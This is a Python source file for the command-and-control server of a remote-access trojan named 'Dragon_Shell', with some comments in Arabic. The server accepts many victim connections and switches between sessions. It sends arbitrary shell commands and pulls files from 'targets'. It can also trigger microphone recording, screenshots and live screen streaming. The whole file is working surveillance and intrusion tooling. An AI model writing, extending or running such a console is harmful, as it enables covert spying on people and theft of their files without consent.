# Server Side - Multi Client Support + Colored Output

## Libraries ###
import platform as pf
import socket as so
import os
import sys
import re
import time
from vidstream import StreamingServer
import threading as th

# =========================================================
# ================== ألوان ANSI ==========================
# =========================================================
class C:
    RESET    = '\033[0m'
    BOLD     = '\033[1m'
    DIM      = '\033[2m'
    ITALIC   = '\033[3m'
    UNDERLINE= '\033[4m'

    BLACK    = '\033[30m'
    RED      = '\033[31m'
    GREEN    = '\033[32m'
    YELLOW   = '\033[33m'
    BLUE     = '\033[34m'
    MAGENTA  = '\033[35m'
    CYAN     = '\033[36m'
    WHITE    = '\033[37m'

    # نسخ فاتحة
    LRED     = '\033[91m'
    LGREEN   = '\033[92m'
    LYELLOW  = '\033[93m'
    LBLUE    = '\033[94m'
    LMAGENTA = '\033[95m'
    LCYAN    = '\033[96m'
    LWHITE   = '\033[97m'


def colorize(text):
    """يضيف ألوان شبيهة بـ Linux ls / shell بناءً على نمط النص"""
    if not text:
        return text

    lines = text.split('\n')
    colored_lines = []
    for line in lines:
        # 🔴 رسائل الأخطاء
        if re.search(r'\b(error|not found|no such|denied|failed|cannot|refused)\b', line, re.I):
            colored_lines.append(f"{C.LRED}{line}{C.RESET}")

        # 🟢 نجاح
        elif re.search(r'\b(done|success|created|removed|finish|complete)\b', line, re.I):
            colored_lines.append(f"{C.LGREEN}{line}{C.RESET}")

        # 📂 سطر يحتوي صلاحيات ls -l مثل: drwxr-xr-x
        elif re.match(r'^[dl\-][rwxst\-]{9}\s', line):
            colored_lines.append(_colorize_ls_line(line))

        # 🟡 تحذير
        elif re.search(r'\b(warn|warning|note)\b', line, re.I):
            colored_lines.append(f"{C.LYELLOW}{line}{C.RESET}")

        # 📁 مسارات Linux
        elif line.startswith('/') or re.match(r'^[A-Za-z]:\\', line):
            colored_lines.append(f"{C.LCYAN}{line}{C.RESET}")

        else:
            colored_lines.append(line)

    return '\n'.join(colored_lines)


def _colorize_ls_line(line):
    """تلوين سطر من مخرجات ls -l بأسلوب bash"""
    parts = line.split(None, 8)
    if len(parts) < 9:
        return line

    perm, links, owner, group, size, month, day, t, name = parts
    # تلوين الصلاحيات
    if perm.startswith('d'):
        perm_c = f"{C.BOLD}{C.LBLUE}{perm}{C.RESET}"
    elif perm.startswith('l'):
        perm_c = f"{C.BOLD}{C.LCYAN}{perm}{C.RESET}"
    elif perm.startswith('-'):
        perm_c = f"{C.LWHITE}{perm}{C.RESET}"
    else:
        perm_c = perm

    # تلوين اسم الملف حسب النوع
    if name.endswith('/'):
        name_c = f"{C.BOLD}{C.LBLUE}{name}{C.RESET}"
    elif name.endswith(('.sh', '.py', '.exe', '.bin', '.run')):
        name_c = f"{C.LGREEN}{name}{C.RESET}"
    elif name.endswith(('.zip', '.tar', '.gz', '.bz2', '.xz', '.rar', '.7z')):
        name_c = f"{C.LRED}{name}{C.RESET}"
    elif name.endswith(('.jpg', '.jpeg', '.png', '.gif', '.bmp', '.mp4', '.mkv', '.avi')):
        name_c = f"{C.LMAGENTA}{name}{C.RESET}"
    elif name.endswith(('.txt', '.md', '.log', '.conf', '.cfg', '.ini', '.json', '.xml', '.yaml', '.yml')):
        name_c = f"{C.LYELLOW}{name}{C.RESET}"
    else:
        name_c = name

    return (f"{perm_c} {links:>3} {owner:<8} {group:<8} {size:>8} "
            f"{month} {day:>2} {t} {name_c}")


def print_prompt():
    """طباعة المطالبة بشكل ملوّن"""
    sys.stdout.write(f"{C.BOLD}{C.LGREEN}Dragon_Shell{C.CYAN}${C.RESET} ")
    sys.stdout.flush()


# =========================================================
# ================== Global Variables =====================
# =========================================================
sock = so.socket(so.AF_INET, so.SOCK_STREAM)
ip = '0.0.0.0'
port = 4000
sock.bind((ip, port))
sock.listen(10)

clients = {}
clients_lock = th.Lock()
next_id = 1
current_id = None
Commands = []


# =========================================================
# ================== Helper Functions =====================
# =========================================================
def clear():
    machine = pf.system()
    if machine.lower() == 'linux':
        os.system('clear')
    elif machine.lower() == 'windows':
        os.system('cls')


def accept_clients():
    global next_id
    while True:
        try:
            conn, addr = sock.accept()
            with clients_lock:
                cid = next_id
                clients[cid] = {'conn': conn, 'addr': addr}
                next_id += 1
            print(f"\n{C.LGREEN}[+] New Client Connected: ID={cid} | "
                  f"{addr[0]}:{addr[1]}{C.RESET}")
            print_prompt()
        except Exception as e:
            print(f"\n{C.LRED}[!] Accept error: {e}{C.RESET}")
            break


def list_clients():
    with clients_lock:
        if not clients:
            print(f"{C.LYELLOW}[!] No clients connected.{C.RESET}")
            return
        print(f"{C.BOLD}{C.LCYAN}+--------+---------------------+--------+{C.RESET}")
        print(f"{C.BOLD}{C.LCYAN}|  ID    |       Address       | Current|{C.RESET}")
        print(f"{C.BOLD}{C.LCYAN}+--------+---------------------+--------+{C.RESET}")
        for cid, info in clients.items():
            mark = f"{C.LGREEN}  <--{C.RESET}" if cid == current_id else "     "
            print(f"|  {C.LYELLOW}{cid:<5}{C.RESET} | "
                  f"{info['addr'][0]}:{info['addr'][1]:<6} |{mark}")
        print(f"{C.BOLD}{C.LCYAN}+--------+---------------------+--------+{C.RESET}")


def get_current_client():
    if current_id is None:
        print(f"{C.LYELLOW}[!] No client selected. Use 'select <id>' first.{C.RESET}")
        return None
    with clients_lock:
        if current_id not in clients:
            print(f"{C.LRED}[!] Client {current_id} no longer connected.{C.RESET}")
            return None
        return clients[current_id]['conn']


def remove_client(cid):
    global current_id
    with clients_lock:
        if cid in clients:
            try:
                clients[cid]['conn'].close()
            except:
                pass
            del clients[cid]
            print(f"\n{C.LYELLOW}[-] Client {cid} disconnected.{C.RESET}")
        if current_id == cid:
            current_id = None
            print(f"{C.LRED}[!] Current client disconnected. "
                  f"Please select another with 'select <id>'.{C.RESET}")


# =========================================================
# ================== Start Accept Thread ==================
# =========================================================
accept_thread = th.Thread(target=accept_clients, daemon=True)
accept_thread.start()

print(f"{C.BOLD}{C.LCYAN}Waiting Connection from clients ....{C.RESET}  ")
print(f"{C.DIM}Commands: sessions | select <id> | exit/stop | clear | history | help{C.RESET}")


# =========================================================
# ====================== Main Loop ========================
# =========================================================
while True:
    try:
        print_prompt()
        Command = input().strip()
    except (EOFError, KeyboardInterrupt):
        print(f"\n{C.LYELLOW}[!] Server shutting down.{C.RESET}")
        break

    if not Command:
        continue

    # ---------- Local Server Commands ----------
    if Command == 'clear':
        clear()
        continue

    if Command == 'history':
        print(f"{C.BOLD}{C.LMAGENTA}++++++++ History ++++++++{C.RESET}")
        for c in Commands:
            print(f"  {C.DIM}{c}{C.RESET}")
        print(f"{C.BOLD}{C.LMAGENTA}++++++++ History ++++++++{C.RESET}")
        continue

    if Command == 'help':
        print(f"""
{C.BOLD}{C.LCYAN}================= Server Commands ================={C.RESET}
  {C.LGREEN}sessions{C.RESET}          : Show all connected clients
  {C.LGREEN}select <id>{C.RESET}       : Switch to a specific client
  {C.LGREEN}exit / stop{C.RESET}       : Close current client connection
  {C.LGREEN}clear{C.RESET}             : Clear server screen
  {C.LGREEN}history{C.RESET}           : Show command history
  {C.LGREEN}help{C.RESET}              : Show this help
  {C.LRED}download{C.RESET}          : Download files from a target{C.RESET}
  {C.LRED}upload{C.RESET}            : Upload files from a target{C.RESET}
  {C.LRED}record (s){C.RESET}        : Record (time by seconds) Microphon from a target{C.RESET}
  {C.LRED}screenshot{C.RESET}        : Screen shot take a photo from a desktop{C.RESET}
  {C.LRED}screenshare{C.RESET}       : Share screen live streem from a target{C.RESET}
  {C.BOLD}{C.LCYAN}==================================================={C.RESET}
""")
        continue

    if Command == 'sessions':
        list_clients()
        continue

    if Command.startswith('select '):
        try:
            new_id = int(Command.split()[1])
            with clients_lock:
                if new_id in clients:
                    current_id = new_id
                    print(f"{C.LGREEN}[+] Switched to client {new_id} | "
                          f"{clients[new_id]['addr'][0]}:{clients[new_id]['addr'][1]}{C.RESET}")
                else:
                    print(f"{C.LRED}[!] Client {new_id} not found.{C.RESET}")
        except (ValueError, IndexError):
            print(f"{C.LYELLOW}[!] Usage: select <id>{C.RESET}")
        continue

    # ---------- Need a selected client ----------
    conn = get_current_client()
    if conn is None:
        continue

    if Command not in Commands:
        Commands.append(Command)

    try:
        conn.send(Command.encode('utf-8'))
    except Exception as e:
        print(f"{C.LRED}[!] Failed to send command: {e}{C.RESET}")
        remove_client(current_id)
        continue

    # ---------- Special commands ----------
    if Command in ('exit', 'stop'):
        remove_client(current_id)
        continue

    elif Command.startswith('download '):
        com = Command.split('download ', 1)
        file_name = os.path.basename(com[1])
        try:
            file_size = conn.recv(1024).decode('utf-8')
            if not file_size.strip().isdigit():
                print(f"{C.LRED}[!] Client: {file_size}{C.RESET}")
                continue
            file_size = int(file_size)
            file_size_kb = file_size / 1024
            file_size_mb = file_size_kb / 1024
            file_size_gb = file_size_mb / 1024
            print(f"{C.LCYAN}File Name:{C.RESET} {C.LYELLOW}{file_name}{C.RESET} "
                  f"{C.LCYAN}Size:{C.RESET} {file_size_gb:.2f} GB | "
                  f"{file_size_mb:.2f} MB | {file_size_kb:.2f} KB")
            chunk_size = 0
            with open(file_name, 'wb') as file:
                while chunk_size < file_size:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    file.write(chunk)
                    chunk_size += len(chunk)
                    progress = (chunk_size / file_size) * 100
                    sys.stdout.write(f"\r{C.LGREEN}File Received :{C.RESET} "
                                     f"{chunk_size}/{file_size} bytes ({progress:.2f}%) ")
                    sys.stdout.flush()
            print(f"\n{C.LGREEN}File Received Done{C.RESET}")
        except Exception as e:
            print(f"{C.LRED}[!] Download error: {e}{C.RESET}")

    elif Command.startswith('upload '):
        com = Command.split("upload ", 1)
        try:
            if os.path.exists(com[1]):
                if os.path.isfile(com[1]):
                    file_name = com[1]
                    file_size = os.path.getsize(com[1])
                    conn.sendall(f'{file_size}'.encode('utf-8'))
                    chunk_size = 0
                    with open(file_name, 'rb') as file:
                        while chunk := file.read(4096):
                            conn.sendall(chunk)
                            chunk_size += len(chunk)
                            progress = (chunk_size / file_size) * 100
                            sys.stdout.write(f"\r{C.LGREEN}File Sent :{C.RESET} "
                                             f"{chunk_size}/{file_size} bytes ({progress:.2f}%) ")
                            sys.stdout.flush()
                    print(f'\n{C.LGREEN}File Sent Done:{C.RESET} {com[1]}')
                else:
                    print(f'{C.LYELLOW}This Not File:{C.RESET} {com[1]}')
            else:
                print(f'{C.LRED}File Not Found:{C.RESET} {com[1]}')
        except Exception as err:
            print(f"{C.LRED}File Not Sent {err}{C.RESET}")

    elif Command.startswith('record '):
        try:
            com = Command.split('record ', 1)
            file_name = conn.recv(1024).decode('utf-8')
            seconds = int(com[1])
            while seconds >= 0:
                sys.stdout.write(f'\r{C.LRED}Recording now ....{C.RESET} {seconds} seconds. ')
                sys.stdout.flush()
                time.sleep(1)
                seconds -= 1
            print(f'\n{C.LGREEN}[+] Recording Finish.{C.RESET}')
            file_size = conn.recv(1024).decode('utf-8')
            file_size = int(file_size)
            file_size_download = 0
            with open(file_name, 'wb') as file:
                while file_size_download < file_size:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    file.write(chunk)
                    file_size_download += len(chunk)
                    progress = (file_size_download / file_size) * 100
                    sys.stdout.write(f'\r{C.LGREEN}File Downloading now:{C.RESET} '
                                     f'{file_size_download}/{file_size} ({progress:.2f}%).')
                    sys.stdout.flush()
            print(f'\n{C.LGREEN}Download Finish:{C.RESET} {file_name} Size: {file_size}')
        except Exception:
            print(f'{C.LRED}Recording Stop.{C.RESET}')

    elif Command == 'screenshot':
        try:
            file_name = conn.recv(1024).decode('utf-8')
            time.sleep(1)
            file_size = conn.recv(1024).decode('utf-8')
            file_size = int(file_size)
            file_size_download = 0
            with open(file_name, 'wb') as file:
                while file_size_download < file_size:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    file.write(chunk)
                    file_size_download += len(chunk)
                    progress = (file_size_download / file_size) * 100
                    sys.stdout.write(f'\r{C.LGREEN}File Downloading Now:{C.RESET} '
                                     f'{file_size_download}/{file_size} ({progress:.2f}%)')
                    sys.stdout.flush()
            print(f'\n{C.LGREEN}Downloading Finish:{C.RESET} {file_name}')
        except Exception:
            print(f'{C.LRED}Not Take ScreenShot{C.RESET}')

    elif Command == 'screenshare':
        print(f"""{C.LCYAN}
        1. 1920X1080 ===> 1080p
        2. 1600X900  ===> 900p
        3. 1280X720  ===> 720p
        4. 1024X768  ===> 480p
        5. 800X600  ===> 360p
        {C.RESET}""")
        Num = input(f"{C.LGREEN}Type number: {C.RESET}")
        try:
            conn.sendall(Num.encode('utf-8'))
            share_port = port + 1 + current_id
            conn.sendall(str(share_port).encode('utf-8'))
            Server_side = StreamingServer(ip, share_port)
            Server_thread = th.Thread(target=Server_side.start_server, daemon=True)
            Server_thread.start()

            status = True
            while status:
                action = input(f"{C.LYELLOW}Type{C.RESET} {C.LRED}'e'{C.RESET} {C.LYELLOW}to close streaming: {C.RESET}")
                if action.lower() == 'e':
                    try:
                        conn.sendall(action.encode('utf-8'))
                    except:
                        pass
                    Server_side.stop_server()
                    status = False
        except Exception as e:
            print(f"{C.LRED}[!] Screen share error: {e}{C.RESET}")

    else:
        # ---------- Command shell عادي ----------
        try:
            time.sleep(0.1)
            conn.settimeout(1.5)
            chunks = []
            while True:
                try:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    chunks.append(chunk)
                    if len(chunk) < 4096:
                        break
                except so.timeout:
                    break
            conn.settimeout(None)
            Data_Received = b''.join(chunks).decode('utf-8', errors='ignore')
            if Data_Received:
                print(colorize(Data_Received), end='')
            else:
                print(f"{C.LYELLOW}[!] No output received from client.{C.RESET}")
        except Exception as e:
            print(f"{C.LRED}[!] Receive error: {e}{C.RESET}")
            remove_client(current_id)
